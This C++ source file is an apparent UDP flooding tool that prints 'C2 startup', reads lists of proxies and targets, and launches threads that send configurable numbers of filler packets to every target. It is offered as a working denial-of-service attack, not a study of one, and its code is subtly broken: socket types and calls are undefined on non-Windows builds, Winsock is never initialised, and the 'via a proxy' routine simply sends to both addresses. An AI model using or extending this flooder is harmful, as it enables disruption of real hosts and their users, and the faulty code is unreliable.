#include <iostream>
#include <fstream>
#include <string>
#include <vector>
#include <thread>
#include <chrono>
#include <cstdint>
#include <cstring>
#ifdef _WIN32
  #include <winsock2.h>
  #pragma comment(lib, "ws2_32.lib")
#else
  #include <sys/socket.h>
  #include <netinet/in.h>
  #include <arpa/inet.h>
#endif
#include "config.h"

using namespace std;

// Simple helper to load a line from a text file into a vector
template<typename T>
vector<T> loadLines(const string &path) {
    ifstream in(path);
    vector<T> v;
    string line;
    while (getline(in, line)) v.push_back(line);
    return v;
}

// Convert a string IP:port into a sockaddr_in
sockaddr_in stringToSock(const string &s) {
    sockaddr_in addr{};
    auto pos = s.find(':');
    addr.sin_family = AF_INET;
    addr.sin_port   = htons(stoi(s.substr(pos + 1)));
    addr.sin_addr.s_addr = inet_addr(s.substr(0, pos).c_str());
    return addr;
}

// Send one packet to a target via a proxy
void sendPacket(const string &proxy, const string &target,
                uint32_t packetSize, uint32_t packetCount) {
    SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) {
        cerr << "socket() failed.\n";
        return;
    }

    // Build the packet payload
    vector<uint8_t> payload(packetSize, 0xAA); // dummy payload

    // Resolve proxy and target addresses
    sockaddr_in proxyAddr  = stringToSock(proxy);
    sockaddr_in targetAddr = stringToSock(target);

    // Send to proxy
    for (uint32_t i = 0; i < packetCount; ++i) {
        sendto(sock, reinterpret_cast<const char*>(payload.data()),
               payload.size(), 0, (sockaddr*)&proxyAddr,
               sizeof(proxyAddr));
        sendto(sock, reinterpret_cast<const char*>(payload.data()),
               payload.size(), 0, (sockaddr*)&targetAddr,
               sizeof(targetAddr));
        this_thread::sleep_for(chrono::milliseconds(10)); // small delay
    }

    closesocket(sock);
}

int main() {
    cout << "C2 startup...\n";

    // Load configuration
    Config cfg = readConfig("config.txt");

    // Load proxy and target lists
    vector<string> proxies  = loadLines<string>(cfg.proxyList);
    vector<string> targets  = loadLines<string>(cfg.targetList);

    // For each proxy, spawn a thread that sends packets to all targets
    vector<thread> threads;
    for (const auto &proxy : proxies) {
        threads.emplace_back([=,&targets,&cfg](){
            for (const auto &tgt : targets) {
                sendPacket(proxy, tgt, cfg.packetSize, cfg.packetCount);
            }
        });
    }

    // Wait for all threads
    for (auto &t : threads) t.join();

    cout << "All packets sent.\n";
    return 0;
}